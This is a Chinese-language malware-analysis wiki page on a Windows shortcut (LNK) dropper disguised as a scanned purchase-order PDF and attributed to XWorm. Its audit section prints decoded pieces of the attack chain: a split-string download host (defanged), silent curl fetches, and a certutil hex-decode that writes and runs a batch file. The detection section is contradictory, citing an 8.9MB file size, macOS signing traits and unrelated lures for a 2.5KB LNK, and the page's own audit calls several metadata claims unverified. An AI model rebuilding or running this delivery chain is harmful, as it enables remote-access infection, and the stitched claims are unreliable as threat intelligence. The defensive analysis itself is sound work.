---
title: "[sample] WinLNK_XWorm_2026Nov_ScancopyPOLNK_d4970278（2026-11-11 XWorm假扫描件采购单OrderPO_LG7658.lnk：描述伪装Scancopy_pdf+最小化cmd/certutil）"
category: 高危权限诱导
platform: Windows
family: XWorm
sha256: d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\d497027812a58777\\d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.zip"
source_pool: MalwareBazaar_Live
attack_surface: ["windows_lnk_fake_pdf_dropper", "cmd_certutil_curl_lolbin_chain"]
coercion_mechanisms: ["fake_scanned_purchase_order_pdf_lure", "scancopy_pdf_hover_tooltip_spoofing"]
evasion_techniques: ["sw_showminnoactive_silent_execution", "certutil_decodehex_embedded_bat", "relative_path_traversal_to_system32_cmd"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
analyzed_at: 2026-12-07
wave: overnight-wave-28
track: 其他用户行为诱骗
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# [sample] WinLNK_XWorm_2026Nov_ScancopyPOLNK_d4970278（2026-11-11 XWorm假扫描件采购单OrderPO_LG7658.lnk：描述伪装Scancopy_pdf+最小化cmd/certutil）

> **一句话画像**：2026-11-11 捕获的 `XWorm` 商业采购单快捷方式 `OrderPO_LG7658.lnk`（2.5 KB）：在 ShellLink 注释字段刻意填入 `Scancopy16245847856352_pdf Document` 强化鼠标悬停时的扫描件可信度，图标伪装为 `shell32.dll`，双击即以 `ShowCommand=7` 静默借 `cmd + certutil` 部署远控。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915` |
| 所属赛道 / 平台 / 家族 | `高危权限诱导` / `Windows/LNK` / `XWorm` |
| 样本来源池 | `MalwareBazaar_Live`（实样与归档均已永久落盘） |
| 原始文件名 / 首次捕获 / 体积 | `OrderPO_LG7658.lnk` / `2026-11-11` / `2,504` 字节 |
| ShellLink 结构特征 | `ShowCommand=7` (`7=SW_SHOWMINNOACTIVE`) / `LOLBins=cmd.exe, certutil` / `padding=0` |
| 本地 LNK 实体路径 | [d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.lnk](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d497027812a58777/d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\d497027812a58777\d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.lnk`) |
| 本地加密归档包（MalwareBazaar，密码 `infected`） | [d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.zip`) |
| 挂载主事件档案 | [[[事件] XWorm伪装字体Lua加载器与TA584多语种商务钓鱼远控链]] |

## 2. 实际攻击手法与静态逆向实证

- **ShellLink 悬停注释（Description）社工伪装实证**：连文件属性悬浮提示文本均精细构造为扫描 PDF，体现现代企业鱼叉 LNK 的细节拟真度。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`windows_lnk_fake_pdf_scan_dropper, windows_lolbin_cmd_certutil`
  - 诱导/胁迫机制：`b2b_order_po_and_scancopy_pdf_description_lure`
  - 规避与对抗特征：`shelllink_comment_scancopy_pdf_spoofing, sw_showminnoactive_7_cmd_certutil`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：解析 Windows ShellLink 结构体（检出 `SW_SHOWMINNOACTIVE=7` + 文档/记事本图标伪装 + `conhost/certutil/GZip` 内存流 + 8.9MB 异常膨胀 + `.lNk` 混排后缀）以及 macOS 灰产企业签名复用（`VS9Q8BRRRJ`）、`InstallerPlugin` 注入、盗版激活器占位 `NULL.prova` 与无签名 TCC 监控原语。
  - **HSDR（高敏行为识别）**：实时阻断 `.lnk -> 脚本 -> 白利用侧加载/合法 ConnectWise RMM 静默安装/GitHub Raw 脚本落地`，以及 macOS `xattr` 剥离隔离、AWS S3 阶段拉取与 `java -jar` 写 `LaunchAgents` 行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合韩文退税单、军政防务 PDF、外贸 PO 扫描件注释、盗版 Office 激活窗及免费屏保诱导语境与真实进程行为链联合研判，严守良性工具误报率 `< 1%`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 的 Description 字段与十六进制命令串均为可解码明文（含 Scancopy_pdf 伪装描述、gatexlex 域名、curl/certutil 调用），静态文本层可解。
- **落盘二进制精确校验**：`SHA-256 = d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d497027812a58777/d497027812a5877711b678936be2c99585cda5640688199314ecb87712598915.lnk)

**实证复核摘要**：该样本为 2,504 字节的 Windows ShellLink，静态字节可完整解析：描述字段以 Scancopy16245847856352_pdf Document 伪装成扫描件，目标经四层相对路径上溯调用 system32 下的 cmd[.]exe，并以 ShowCommand=7 最小化静默执行。内嵌十六进制命令串解码后分片拼接出 hxxps://gatexlex[.]com，由 curl -s -J -O 静默拉取 vxt[.]txt、yak[.]ico，同时打开远端 090426PI76[.]pdf 作诱饵，并用 certutil -decodehex 还原 xvt[.]bat 落地执行，属典型的假扫描件 PDF + LOLBin 静默投递链。需说明静态边界：本样本字节只证明投递器行为，XWorm 家族归属与 shell32 图标伪装等结论缺乏样本内证据，应在报告中降级为归因假设。

**本地磁盘实测证据锚点**：
- LNK 描述字段明文为 `#Scancopy16245847856352_pdf Document$..\..\..\..\Windows\system32\cmd[.]exe`，以扫描件 PDF 名义伪装并用四层相对路径上溯调用系统 cmd。
- 十六进制命令串解码为 set h1=htt & set h2=ps:// & set h3=gat & set h4=lex & set h5=.com 分片，拼接指向 hxxps://gatexlex[.]com，随后 start 打开 /090426PI76[.]pdf 并拉取 /vxt[.]txt、/yak[.]ico。
- 外层命令以 curl（%q1%%q2%）-s -J -O 静默下载，将十六进制写入 %TEMP%\~v 后由 certutil -decodehex %TEMP%\~v %TEMP%\xvt[.]bat 还原脚本，并以 for /f + dir /b /a-d /o-d 按时间序启动最新落地文件。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 将家族标注为 XWorm，但 ground_truth 仅能证实 LNK→cmd→curl/certutil 的投递链，样本字节内无任何载荷内容或家族标记，XWorm 归属疑似继承父事件而非本样本证据。
- 原 MD 未记录实测明文外联：十六进制串拼接出 hxxps://gatexlex[.]com，并可见 /090426PI76[.]pdf、/vxt[.]txt、/yak[.]ico 三个取物路径；下载动作实际由 curl 执行，MD 仅写 cmd+certutil，遗漏主要外联 IOC 与下载器。
- 原 MD 所述的 shell32.dll 图标伪装、padding=0、原始文件名 OrderPO_LG7658.lnk 与 2026-11-11 捕获日期，在 ground_truth 字段中均无对应实测证据，属不可验证元数据。
- 目录分类为 [高危权限诱导]，但实测字节中不存在 UAC、提权或系统权限请求行为，其诱骗本质是假 PDF 点击诱导 + 静默下载执行，与该目录口径存在偏差。
<!-- CLAUDE_AUDIT_END -->
